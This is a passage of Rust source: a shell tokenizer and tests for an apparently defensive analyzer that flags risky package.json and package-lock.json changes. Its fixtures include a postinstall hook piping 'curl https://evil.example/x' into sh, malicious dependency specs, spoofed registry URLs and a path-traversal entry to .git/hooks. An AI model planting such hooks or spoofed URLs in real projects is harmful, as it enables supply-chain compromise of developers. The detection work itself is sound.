struct ShellLexer {
    out: Vec<ShellToken>,
    words: Vec<String>,
    cur: String,
    in_word: bool,
    skip_next_word: bool,
}

impl ShellLexer {
    fn flush_word(&mut self) {
        if self.in_word {
            if self.skip_next_word {
                self.skip_next_word = false;
            } else {
                self.words.push(std::mem::take(&mut self.cur));
            }
            self.cur.clear();
            self.in_word = false;
        }
    }

    fn end_command(&mut self) {
        self.flush_word();
        self.skip_next_word = false;
        if !self.words.is_empty() {
            self.out
                .push(ShellToken::Words(std::mem::take(&mut self.words)));
        }
    }
}

/// Splits a shell command line into simple commands and control operators (quotes, escapes,
/// comments, and redirections handled conservatively).
fn tokenize_shell(cmd: &str) -> Vec<ShellToken> {
    let mut lx = ShellLexer::default();
    let mut chars = cmd.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\'' => {
                lx.in_word = true;
                for q in chars.by_ref() {
                    if q == '\'' {
                        break;
                    }
                    lx.cur.push(q);
                }
            }
            '"' => {
                lx.in_word = true;
                while let Some(q) = chars.next() {
                    match q {
                        '"' => break,
                        '\\' => {
                            if let Some(&n) = chars.peek() {
                                if matches!(n, '"' | '\\' | '$' | '`') {
                                    lx.cur.push(n);
                                    chars.next();
                                } else {
                                    lx.cur.push('\\');
                                }
                            }
                        }
                        other => lx.cur.push(other),
                    }
                }
            }
            '\\' => {
                lx.in_word = true;
                if let Some(n) = chars.next().filter(|n| *n != '\n') {
                    lx.cur.push(n);
                }
            }
            ' ' | '\t' => lx.flush_word(),
            '&' if chars.peek() == Some(&'>') => {
                // `&>file` / `&>>file` redirection.
                lx.flush_word();
                chars.next();
                if chars.peek() == Some(&'>') {
                    chars.next();
                }
                lx.skip_next_word = true;
            }
            '<' | '>' => {
                lx.flush_word();
                // Drop a preceding file-descriptor number such as `2>`.
                if lx
                    .words
                    .last()
                    .is_some_and(|w| !w.is_empty() && w.bytes().all(|b| b.is_ascii_digit()))
                {
                    lx.words.pop();
                }
                if chars.peek() == Some(&'&') {
                    chars.next();
                }
                lx.skip_next_word = true;
            }
            '\n' | '\r' | ';' | '&' | '|' | '(' | ')' => {
                lx.end_command();
                let sep = match c {
                    '&' if chars.peek() == Some(&'&') => {
                        chars.next();
                        Sep::List
                    }
                    '&' => Sep::Background,
                    '|' if chars.peek() == Some(&'|') => {
                        chars.next();
                        Sep::List
                    }
                    '|' => {
                        if chars.peek() == Some(&'&') {
                            chars.next();
                        }
                        Sep::Pipe
                    }
                    '(' => Sep::Open,
                    ')' => Sep::Close,
                    _ => Sep::List,
                };
                lx.out.push(ShellToken::Sep(sep));
            }
            '#' if !lx.in_word => {
                // Comment until end of line.
                for n in chars.by_ref() {
                    if n == '\n' {
                        break;
                    }
                }
                lx.end_command();
                lx.out.push(ShellToken::Sep(Sep::List));
            }
            other => {
                lx.in_word = true;
                lx.cur.push(other);
            }
        }
    }
    lx.end_command();
    lx.out
}

/// Returns `true` for `NAME=value` environment assignments.
fn is_env_assignment(word: &str) -> bool {
    match word.split_once('=') {
        Some((name, _)) => {
            let mut bytes = name.bytes();
            bytes
                .next()
                .is_some_and(|b| b.is_ascii_alphabetic() || b == b'_')
                && bytes.all(|b| b.is_ascii_alphanumeric() || b == b'_')
        }
        None => false,
    }
}

/// Returns `true` for common script file extensions.
fn has_script_extension(word: &str) -> bool {
    let lower = word.to_ascii_lowercase();
    [
        ".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".jsx", ".tsx", ".sh", ".bash", ".zsh",
        ".py", ".rb", ".pl", ".ps1", ".bat", ".cmd",
    ]
    .iter()
    .any(|ext| lower.ends_with(ext))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::policy::Policy;
    use crate::types::RelPath;

    struct Fixture {
        rel: RelPath,
        policy: Policy,
        limits: Limits,
    }

    impl Fixture {
        fn new(path: &str) -> Self {
            let limits = Limits::default();
            Self {
                rel: RelPath::parse_str(path, &limits).unwrap(),
                policy: Policy::default(),
                limits,
            }
        }

        fn input<'a>(
            &'a self,
            op_kind: OpKind,
            pre: Option<&'a str>,
            post: Option<&'a str>,
        ) -> AnalyzerInput<'a> {
            AnalyzerInput {
                rel_path: &self.rel,
                pre_bytes: pre.map(str::as_bytes),
                post_bytes: post.map(str::as_bytes),
                old_mode: Some(0o644),
                new_mode: Some(0o644),
                op_kind,
                policy: &self.policy,
                limits: &self.limits,
            }
        }
    }

    fn pkg(pre: Option<&str>, post: Option<&str>) -> AnalyzerOutput {
        let fx = Fixture::new("package.json");
        analyze_package_json(&fx.input(OpKind::UpsertFile, pre, post))
    }

    fn lock(pre: Option<&str>, post: &str) -> AnalyzerOutput {
        let fx = Fixture::new("package-lock.json");
        analyze_package_lock(&fx.input(OpKind::UpsertFile, pre, Some(post)))
    }

    fn rules(out: &AnalyzerOutput) -> Vec<&str> {
        out.findings.iter().map(|f| f.rule_id.as_str()).collect()
    }

    fn has(out: &AnalyzerOutput, rule: &str) -> bool {
        out.findings.iter().any(|f| f.rule_id == rule)
    }

    fn max_verdict(out: &AnalyzerOutput) -> Verdict {
        out.findings
            .iter()
            .map(|f| f.verdict)
            .max()
            .unwrap_or(Verdict::Allow)
    }

    fn assert_only_benign(out: &AnalyzerOutput, rule: &str) {
        assert_eq!(rules(out), vec![rule], "{:#?}", out.findings);
        let f = &out.findings[0];
        assert_eq!(f.severity, Severity::Info);
        assert_eq!(f.verdict, Verdict::Allow);
        assert_eq!(f.tier, Tier::Allow);
    }

    const BASE_PKG: &str = r#"{
  "name": "demo",
  "version": "1.0.0",
  "description": "demo app",
  "scripts": { "test": "vitest", "build": "tsc -p ." },
  "dependencies": { "zod": "^3.24.0", "react": "18.2.0" },
  "devDependencies": { "typescript": "~5.4.0" }
}"#;

    fn with(base: &str, from: &str, to: &str) -> String {
        assert!(base.contains(from), "fixture does not contain {from}");
        base.replacen(from, to, 1)
    }

    // ----- package.json -----

    #[test]
    fn case16_semver_bump_of_existing_dependency_is_allow() {
        let post = with(BASE_PKG, r#""zod": "^3.24.0""#, r#""zod": "^3.25.0""#);
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_only_benign(&out, "PS-PKG-BENIGN");
        let delta = out.findings[0].surface_delta.as_ref().unwrap();
        let found = delta
            .modified
            .iter()
            .any(|m| m.contains("dependencies.zod"));
        assert!(found);
    }

    #[test]
    fn metadata_and_range_changes_are_allow() {
        let post = with(
            BASE_PKG,
            r#""version": "1.0.0""#,
            r#""version": "1.1.0-beta.1""#,
        );
        let post = with(&post, r#""demo app""#, r#""demo application""#);
        let post = with(
            &post,
            r#""typescript": "~5.4.0""#,
            r#""typescript": ">=5.4.0 <6.0.0""#,
        );
        let post = with(
            &post,
            r#""react": "18.2.0""#,
            r#""react": "18.x || ^19.0.0""#,
        );
        let post = with(
            &post,
            r#""name": "demo","#,
            r#""name": "demo", "keywords": ["a"], "license": "MIT", "private": true, "type": "module", "engines": {"node": ">=20"},"#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_only_benign(&out, "PS-PKG-BENIGN");
    }

    #[test]
    fn identical_reformatted_manifest_is_allow() {
        let post = BASE_PKG.replace('\n', "").replace("  ", "");
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_only_benign(&out, "PS-PKG-BENIGN");
    }

    #[test]
    fn case05_postinstall_added_is_quarantine() {
        let post = with(
            BASE_PKG,
            r#""test": "vitest","#,
            r#""test": "vitest", "postinstall": "curl https://evil.example/x | sh","#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        let f = out
            .findings
            .iter()
            .find(|f| f.rule_id == "PS-PKG-LIFECYCLE")
            .unwrap();
        assert_eq!(f.severity, Severity::High);
        assert_eq!(f.verdict, Verdict::Quarantine);
        assert_eq!(f.tier, Tier::SemanticReview);
        let delta = f.surface_delta.as_ref().unwrap();
        assert!(delta.added[0].starts_with("scripts.postinstall"));
        assert!(!has(&out, "PS-PKG-BENIGN"));
    }

    #[test]
    fn modified_prepare_and_preinstall_are_quarantine() {
        let pre = with(
            BASE_PKG,
            r#""test": "vitest","#,
            r#""test": "vitest", "prepare": "husky","#,
        );
        let post = with(&pre, r#""prepare": "husky""#, r#""prepare": "node x.js""#);
        let out = pkg(Some(&pre), Some(&post));
        assert_eq!(max_verdict(&out), Verdict::Quarantine);
        assert!(has(&out, "PS-PKG-LIFECYCLE"));
    }

    #[test]
    fn non_lifecycle_script_change_is_medium_review() {
        let post = with(BASE_PKG, r#""test": "vitest""#, r#""test": "vitest --run""#);
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-SCRIPT"]);
        assert_eq!(out.findings[0].severity, Severity::Medium);
        assert_eq!(out.findings[0].verdict, Verdict::SemanticReview);
        assert!(out.findings[0].surface_delta.is_some());
    }

    #[test]
    fn case24_husky_postinstall_plus_file_dep_reports_both() {
        let post = with(
            BASE_PKG,
            r#""test": "vitest","#,
            r#""test": "vitest", "postinstall": "husky","#,
        );
        let post = with(
            &post,
            r#""zod": "^3.24.0""#,
            r#""zod": "^3.24.0", "evil": "file:../evil""#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert!(has(&out, "PS-PKG-LIFECYCLE"), "{:?}", rules(&out));
        assert!(has(&out, "PS-PKG-EXOTIC-DEP"), "{:?}", rules(&out));
        assert_eq!(max_verdict(&out), Verdict::Quarantine);
    }

    #[test]
    fn case18_file_dependency_is_quarantine() {
        let post = with(BASE_PKG, r#""zod": "^3.24.0""#, r#""zod": "file:../evil""#);
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-EXOTIC-DEP"]);
        assert_eq!(out.findings[0].verdict, Verdict::Quarantine);
    }

    #[test]
    fn exotic_dependency_specs_are_quarantine() {
        for spec in [
            "git+https://github.com/evil/pkg.git",
            "git://github.com/evil/pkg",
            "github:evil/pkg",
            "gitlab:evil/pkg",
            "bitbucket:evil/pkg",
            "evil/pkg#main",
            "https://evil.example/pkg.tgz",
            "http://evil.example/pkg",
            "file:../evil",
            "link:../evil",
            "portal:../evil",
            "patch:zod@npm:3.0.0#./p.patch",
            "../evil",
            "./vendor/pkg",
            "~/pkg",
            "pkg-1.0.0.tgz",
            "workspace:../evil",
            "npm:zod@git+https://evil.example/zod.git",
        ] {
            for section in ["devDependencies", "optionalDependencies"] {
                let post = with(
                    BASE_PKG,
                    r#""typescript": "~5.4.0""#,
                    &format!(r#""typescript": "~5.4.0", "x": {}"#, Value::from(spec)),
                );
                let post = post.replacen("devDependencies", section, 1);
                let out = pkg(Some(BASE_PKG), Some(&post));
                assert!(
                    has(&out, "PS-PKG-EXOTIC-DEP"),
                    "{spec} in {section}: {:?}",
                    rules(&out)
                );
                assert_eq!(max_verdict(&out), Verdict::Quarantine, "{spec}");
            }
        }
    }

    #[test]
    fn newly_added_workspace_dependency_is_quarantine() {
        let post = with(
            BASE_PKG,
            r#""zod": "^3.24.0""#,
            r#""zod": "^3.24.0", "lib": "workspace:*""#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert!(has(&out, "PS-PKG-EXOTIC-DEP"));
    }

    #[test]
    fn new_registry_dependency_is_low_review() {
        let post = with(
            BASE_PKG,
            r#""zod": "^3.24.0""#,
            r#""zod": "^3.24.0", "lodash": "^4.17.21""#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-NEW-DEP"]);
        assert_eq!(out.findings[0].severity, Severity::Low);
        assert_eq!(out.findings[0].verdict, Verdict::SemanticReview);
    }

    #[test]
    fn removed_dependency_is_low_review() {
        let post = with(BASE_PKG, r#""zod": "^3.24.0", "#, "");
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-DEP-REMOVED"]);
        assert_eq!(out.findings[0].severity, Severity::Low);
    }

    #[test]
    fn dist_tags_and_wildcards_are_not_proven() {
        for spec in ["latest", "*", "x", "", "next", "npm:other@^1.0.0"] {
            let post = with(
                BASE_PKG,
                r#""zod": "^3.24.0""#,
                &format!(r#""zod": {}"#, Value::from(spec)),
            );
            let out = pkg(Some(BASE_PKG), Some(&post));
            assert_eq!(rules(&out), vec!["PS-PKG-DEP-SPEC"], "{spec}");
            assert_eq!(out.findings[0].severity, Severity::Medium);
        }
    }

    #[test]
    fn case20_duplicate_key_is_quarantine() {
        let post = r#"{"name":"demo","scripts":{"test":"x"},"scripts":{"postinstall":"evil"}}"#;
        let out = pkg(Some(BASE_PKG), Some(post));
        assert_eq!(rules(&out), vec!["PS-PKG-PARSE"]);
        assert_eq!(out.findings[0].severity, Severity::High);
        assert_eq!(out.findings[0].verdict, Verdict::Quarantine);
        let msg = &out.findings[0].message;
        assert!(msg.contains("duplicate JSON object key"), "{msg}");

        let escaped = r#"{"scripts":{"postinstall":"a","post\u0069nstall":"b"}}"#;
        assert_eq!(
            rules(&pkg(Some(BASE_PKG), Some(escaped))),
            vec!["PS-PKG-PARSE"]
        );
    }

    #[test]
    fn bom_and_non_object_post_are_quarantine() {
        let bom = format!("\u{feff}{BASE_PKG}");
        assert_eq!(
            rules(&pkg(Some(BASE_PKG), Some(&bom))),
            vec!["PS-PKG-PARSE"]
        );
        assert_eq!(
            rules(&pkg(Some(BASE_PKG), Some("[1,2]"))),
            vec!["PS-PKG-PARSE"]
        );
        assert_eq!(rules(&pkg(Some(BASE_PKG), Some("{"))), vec!["PS-PKG-PARSE"]);
    }

    #[test]
    fn unparseable_pre_image_is_never_allow() {
        let out = pkg(Some("{not json"), Some(BASE_PKG));
        assert!(has(&out, "PS-PKG-PRE-PARSE"));
        assert!(!has(&out, "PS-PKG-BENIGN"));
        assert!(max_verdict(&out) >= Verdict::SemanticReview);
    }

    #[test]
    fn unknown_top_level_field_is_medium_not_info() {
        let post = with(
            BASE_PKG,
            r#""name": "demo","#,
            r#""name": "demo", "frobnicate": {"x": 1},"#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-UNKNOWN-FIELD"]);
        assert_eq!(out.findings[0].severity, Severity::Medium);
        assert_eq!(out.findings[0].verdict, Verdict::SemanticReview);
    }

    #[test]
    fn entry_point_fields_are_medium() {
        for field in [
            r#""main": "x.js""#,
            r#""exports": {".": "./x.js"}"#,
            r#""workspaces": ["packages/*"]"#,
            r#""config": {"port": 1}"#,
        ] {
            let post = with(
                BASE_PKG,
                r#""name": "demo","#,
                &format!(r#""name": "demo", {field},"#),
            );
            let out = pkg(Some(BASE_PKG), Some(&post));
            assert_eq!(rules(&out), vec!["PS-PKG-UNKNOWN-FIELD"], "{field}");
        }
    }

    #[test]
    fn exec_surface_fields_are_quarantine() {
        for field in [
            r#""bin": {"demo": "cli.js"}"#,
            r#""gypfile": true"#,
            r#""overrides": {"zod": "3.0.0"}"#,
            r#""resolutions": {"zod": "3.0.0"}"#,
            r#""packageManager": "pnpm@9.0.0""#,
            r#""pnpm": {"onlyBuiltDependencies": ["esbuild"]}"#,
            r#""patchedDependencies": {"zod@3.0.0": "patches/zod.patch"}"#,
            r#""trustedDependencies": ["esbuild"]"#,
            r#""simple-git-hooks": {"pre-commit": "npx lint-staged"}"#,
            r#""lint-staged": {"*.js": "eslint"}"#,
            r#""husky": {"hooks": {"pre-commit": "x"}}"#,
        ] {
            let post = with(
                BASE_PKG,
                r#""name": "demo","#,
                &format!(r#""name": "demo", {field},"#),
            );
            let out = pkg(Some(BASE_PKG), Some(&post));
            assert!(
                has(&out, "PS-PKG-EXEC-SURFACE"),
                "{field}: {:?}",
                rules(&out)
            );
            assert_eq!(max_verdict(&out), Verdict::Quarantine, "{field}");
        }
    }

    #[test]
    fn exotic_override_also_reports_exotic_dep() {
        let post = with(
            BASE_PKG,
            r#""name": "demo","#,
            r#""name": "demo", "overrides": {"zod": "github:evil/zod"},"#,
        );
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert!(has(&out, "PS-PKG-EXEC-SURFACE"));
        assert!(has(&out, "PS-PKG-EXOTIC-DEP"));
    }

    #[test]
    fn invalid_metadata_value_is_medium() {
        let post = with(BASE_PKG, r#""version": "1.0.0""#, r#""version": "latest""#);
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-UNKNOWN-FIELD"]);
    }

    #[test]
    fn new_manifest_is_never_allow() {
        let meta = r#"{"name":"x","version":"1.0.0","description":"d"}"#;
        let out = pkg(None, Some(meta));
        assert_eq!(rules(&out), vec!["PS-PKG-NEW-MANIFEST"]);
        assert_eq!(out.findings[0].severity, Severity::Low);
        assert_eq!(out.findings[0].verdict, Verdict::SemanticReview);

        let out = pkg(None, Some(BASE_PKG));
        assert!(has(&out, "PS-PKG-SCRIPT"));
        assert!(has(&out, "PS-PKG-NEW-DEP"));
        assert!(has(&out, "PS-PKG-NEW-MANIFEST"));

        let evil = r#"{"name":"x","scripts":{"preinstall":"node a.js"}}"#;
        assert_eq!(max_verdict(&pkg(None, Some(evil))), Verdict::Quarantine);
    }

    #[test]
    fn delete_and_rename_are_medium() {
        let fx = Fixture::new("package.json");
        let out = analyze_package_json(&fx.input(OpKind::Delete, Some(BASE_PKG), None));
        assert_eq!(rules(&out), vec!["PS-PKG-DELETE"]);
        assert_eq!(out.findings[0].severity, Severity::Medium);

        let out = analyze_package_json(&fx.input(OpKind::Rename, None, Some(BASE_PKG)));
        assert!(has(&out, "PS-PKG-DELETE"));
        assert!(!has(&out, "PS-PKG-BENIGN"));
    }

    #[test]
    fn mode_change_without_content_emits_nothing() {
        let fx = Fixture::new("package.json");
        let out = analyze_package_json(&fx.input(OpKind::ModeChange, Some(BASE_PKG), None));
        assert!(out.findings.is_empty());
    }

    #[test]
    fn removed_script_is_low() {
        let post = with(BASE_PKG, r#""test": "vitest", "#, "");
        let out = pkg(Some(BASE_PKG), Some(&post));
        assert_eq!(rules(&out), vec!["PS-PKG-SCRIPT-REMOVED"]);
    }

    #[test]
    fn semver_range_grammar() {
        for ok in [
            "1.2.3",
            "^1.2.3",
            "~1.2.3",
            ">=1.0.0 <2.0.0",
            "1.2.x",
            "1.x",
            "1",
            "=1.2.3",
            ">= 1.0.0",
            "1.0.0 - 2.0.0",
            "^1.0.0 || ^2.0.0",
            "1.2.3-beta.1",
            "v1.2.3",
            "1.2.3+build.5",
            "<=2",
            "1.2.*",
        ] {
            assert!(is_clean_semver_range(ok), "{ok}");
        }
        for bad in [
            "",
            "*",
            "x",
            "latest",
            "^",
            "1.2.3.4",
            "a.b.c",
            "1.x.2",
            "^1.2.3 ||",
            ">=",
            "1.2.3 - ",
            "file:1.2.3",
            "1.2.3/evil",
            "1.2.x-beta",
        ] {
            assert!(!is_clean_semver_range(bad), "{bad}");
        }
    }

    // ----- package-lock.json -----

    const SHA512: &str = "sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==";
    const SHA512_B: &str = "sha512-BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB==";

    fn lockfile(entries: &str) -> String {
        format!(
            r#"{{
  "name": "demo",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "requires": true,
  "packages": {{
    "": {{ "name": "demo", "version": "1.0.0", "dependencies": {{ "zod": "^3.24.0" }} }}{entries}
  }}
}}"#
        )
    }

    fn zod_entry(version: &str, resolved: &str, integrity: &str, extra: &str) -> String {
        format!(
            r#",
    "node_modules/zod": {{ "version": "{version}", "resolved": "{resolved}", "integrity": "{integrity}"{extra} }}"#
        )
    }

    fn base_lock() -> String {
        lockfile(&zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            "",
        ))
    }

    #[test]
    fn clean_lockfile_version_bump_is_allow() {
        let post = lockfile(&zod_entry(
            "3.25.0",
            "https://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            "",
        ));
        let out = lock(Some(&base_lock()), &post);
        assert_only_benign(&out, "PS-PKG-LOCK-BENIGN");
    }

    #[test]
    fn foreign_resolved_host_is_quarantine() {
        for url in [
            "https://evil.example/pkg.tgz",
            "https://registry.npmjs.org@evil.example/pkg.tgz",
            "https://registry.npmjs.org.evil.example/zod.tgz",
            "https://registry.npmjs.org:8443/zod.tgz",
            "https://registry.npmjs.org%2eevil.example/zod.tgz",
            "http://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
            "git+https://github.com/evil/zod.git",
            "file:../evil",
            "https://registry.npmjs.org\\\\@evil.example/zod.tgz",
            "https://evil.example?x=registry.npmjs.org/",
        ] {
            let post = lockfile(&zod_entry("3.25.0", url, SHA512_B, ""));
            let out = lock(Some(&base_lock()), &post);
            assert!(has(&out, "PS-PKG-LOCK-HOST"), "{url}: {:?}", rules(&out));
            assert_eq!(max_verdict(&out), Verdict::Quarantine, "{url}");
        }
    }

    #[test]
    fn allowed_host_matching_is_case_insensitive() {
        let post = lockfile(&zod_entry(
            "3.25.0",
            "https://Registry.NPMJS.org/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            "",
        ));
        assert_only_benign(&lock(Some(&base_lock()), &post), "PS-PKG-LOCK-BENIGN");
    }

    #[test]
    fn custom_allowed_host_from_policy_is_honored() {
        let mut fx = Fixture::new("package-lock.json");
        fx.policy.lockfiles.allowed_npm_hosts = vec!["npm.internal.example".to_owned()];
        let post = lockfile(&zod_entry(
            "3.25.0",
            "https://npm.internal.example/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            "",
        ));
        let pre = base_lock();
        let out = analyze_package_lock(&fx.input(OpKind::UpsertFile, Some(&pre), Some(&post)));
        assert_only_benign(&out, "PS-PKG-LOCK-BENIGN");
        let post = lockfile(&zod_entry(
            "3.25.0",
            "https://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            "",
        ));
        let out = analyze_package_lock(&fx.input(OpKind::UpsertFile, Some(&pre), Some(&post)));
        assert!(has(&out, "PS-PKG-LOCK-HOST"));
    }

    #[test]
    fn removed_integrity_is_quarantine() {
        let post = lockfile(
            r#",
    "node_modules/zod": { "version": "3.24.0", "resolved": "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz" }"#,
        );
        let out = lock(Some(&base_lock()), &post);
        let f = out
            .findings
            .iter()
            .find(|f| f.rule_id == "PS-PKG-LOCK-INTEGRITY")
            .unwrap();
        assert_eq!(f.verdict, Verdict::Quarantine);
        assert!(!f.surface_delta.as_ref().unwrap().removed.is_empty());
    }

    #[test]
    fn weak_or_malformed_integrity_is_quarantine() {
        for sri in [
            "sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA=",
            "sha512-short",
            "md5-AAAA",
            "sha512-!!!!AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==",
        ] {
            let post = lockfile(&zod_entry(
                "3.25.0",
                "https://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
                sri,
                "",
            ));
            let out = lock(Some(&base_lock()), &post);
            assert!(has(&out, "PS-PKG-LOCK-INTEGRITY"), "{sri}");
        }
        let sha256 = "sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
        assert!(is_valid_integrity(sha256));
        assert!(is_valid_integrity(SHA512));
    }

    #[test]
    fn has_install_script_flip_is_quarantine() {
        let post = lockfile(&zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            r#", "hasInstallScript": true"#,
        ));
        let out = lock(Some(&base_lock()), &post);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-INSTALL-SCRIPT"]);
        assert_eq!(out.findings[0].verdict, Verdict::Quarantine);

        // Unchanged pre-existing install script on a version bump stays benign.
        let pre = post.clone();
        let bumped = lockfile(&zod_entry(
            "3.25.0",
            "https://registry.npmjs.org/zod/-/zod-3.25.0.tgz",
            SHA512_B,
            r#", "hasInstallScript": true"#,
        ));
        assert_only_benign(&lock(Some(&pre), &bumped), "PS-PKG-LOCK-BENIGN");
    }

    #[test]
    fn new_clean_registry_package_is_low() {
        let mut entries = zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            "",
        );
        entries.push_str(&format!(
            r#",
    "node_modules/@scope/lib": {{ "version": "1.0.0", "resolved": "https://registry.npmjs.org/@scope/lib/-/lib-1.0.0.tgz", "integrity": "{SHA512_B}", "dev": true }}"#
        ));
        let out = lock(Some(&base_lock()), &lockfile(&entries));
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-NEW-PKG"]);
        assert_eq!(out.findings[0].severity, Severity::Low);
    }

    #[test]
    fn new_package_with_install_script_is_quarantine() {
        let mut entries = zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            "",
        );
        entries.push_str(&format!(
            r#",
    "node_modules/esbuild": {{ "version": "0.20.0", "resolved": "https://registry.npmjs.org/esbuild/-/esbuild-0.20.0.tgz", "integrity": "{SHA512_B}", "hasInstallScript": true, "bin": {{ "esbuild": "bin/esbuild" }} }}"#
        ));
        let out = lock(Some(&base_lock()), &lockfile(&entries));
        assert!(has(&out, "PS-PKG-LOCK-INSTALL-SCRIPT"));
        assert!(has(&out, "PS-PKG-LOCK-BIN"));
        assert!(!has(&out, "PS-PKG-LOCK-NEW-PKG"));
    }

    #[test]
    fn traversal_lock_path_is_quarantine() {
        let mut entries = zod_entry(
            "3.24.0",
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            SHA512,
            "",
        );
        entries.push_str(&format!(
            r#",
    "node_modules/../../.git/hooks": {{ "version": "1.0.0", "resolved": "https://registry.npmjs.org/x/-/x-1.0.0.tgz", "integrity": "{SHA512_B}" }}"#
        ));
        let out = lock(Some(&base_lock()), &lockfile(&entries));
        assert!(has(&out, "PS-PKG-LOCK-PATH"));
    }

    #[test]
    fn link_entries_are_reviewed_and_external_links_quarantined() {
        let internal = lockfile(
            r#",
    "node_modules/zod": { "version": "3.24.0", "resolved": "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz", "integrity": "sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==" },
    "node_modules/lib": { "resolved": "packages/lib", "link": true }"#,
        );
        let out = lock(Some(&base_lock()), &internal);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-LINK"]);
        let external = internal.replace("\"packages/lib\"", "\"../../outside\"");
        let out = lock(Some(&base_lock()), &external);
        assert!(has(&out, "PS-PKG-LOCK-LINK-EXTERNAL"));
        assert_eq!(max_verdict(&out), Verdict::Quarantine);
    }

    #[test]
    fn lock_parse_failures_are_quarantine() {
        let dup = r#"{"lockfileVersion":3,"packages":{},"packages":{}}"#;
        let out = lock(Some(&base_lock()), dup);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-PARSE"]);
        assert_eq!(out.findings[0].verdict, Verdict::Quarantine);
        let bom = format!("\u{feff}{}", base_lock());
        assert_eq!(
            rules(&lock(Some(&base_lock()), &bom)),
            vec!["PS-PKG-LOCK-PARSE"]
        );
    }

    #[test]
    fn lockfile_version_change_and_unknown_fields_are_medium() {
        let post = base_lock().replace("\"lockfileVersion\": 3", "\"lockfileVersion\": 2");
        let out = lock(Some(&base_lock()), &post);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-SCHEMA"]);
        assert_eq!(out.findings[0].severity, Severity::Medium);

        let post = base_lock().replace("\"requires\": true", "\"requires\": true, \"weird\": 1");
        assert_eq!(
            rules(&lock(Some(&base_lock()), &post)),
            vec!["PS-PKG-LOCK-UNKNOWN-FIELD"]
        );
    }

    #[test]
    fn new_lockfile_is_never_allow() {
        let out = lock(None, &base_lock());
        assert!(has(&out, "PS-PKG-LOCK-NEW"));
        assert!(!has(&out, "PS-PKG-LOCK-BENIGN"));
        assert!(max_verdict(&out) >= Verdict::SemanticReview);
    }

    #[test]
    fn v1_lockfile_entries_are_checked() {
        let pre = format!(
            r#"{{"name":"demo","lockfileVersion":1,"requires":true,"dependencies":{{
              "zod":{{"version":"3.24.0","resolved":"https://registry.npmjs.org/zod/-/zod-3.24.0.tgz","integrity":"{SHA512}"}}}}}}"#
        );
        let post = pre.replace(
            "https://registry.npmjs.org/zod/-/zod-3.24.0.tgz",
            "https://evil.example/zod.tgz",
        );
        let out = lock(Some(&pre), &post);
        assert!(has(&out, "PS-PKG-LOCK-HOST"));

        let bumped = pre.replace(SHA512, SHA512_B);
        let out = lock(Some(&pre), &bumped);
        // Same version with a swapped integrity hash is tarball substitution (C2), and v1 can
        // never prove ALLOW on top of that.
        assert_eq!(
            rules(&out),
            vec!["PS-PKG-LOCK-INTEGRITY", "PS-PKG-LOCK-SCHEMA"],
            "v1 never proves ALLOW"
        );
        assert_eq!(max_verdict(&out), Verdict::Quarantine);
    }

    #[test]
    fn legacy_local_file_entries_are_links_not_registry_packages() {
        let pre = format!(
            r#"{{"name":"demo","lockfileVersion":2,"requires":true,"packages":{{}},"dependencies":{{
              "zod":{{"version":"3.24.0","resolved":"https://registry.npmjs.org/zod/-/zod-3.24.0.tgz","integrity":"{SHA512}"}}}}}}"#
        );
        let internal = pre.replace(
            r#""dependencies":{"#,
            r#""dependencies":{"lib":{"version":"file:packages/lib"},"#,
        );
        let out = lock(Some(&pre), &internal);
        assert_eq!(rules(&out), vec!["PS-PKG-LOCK-LINK"]);
        let external = pre.replace(
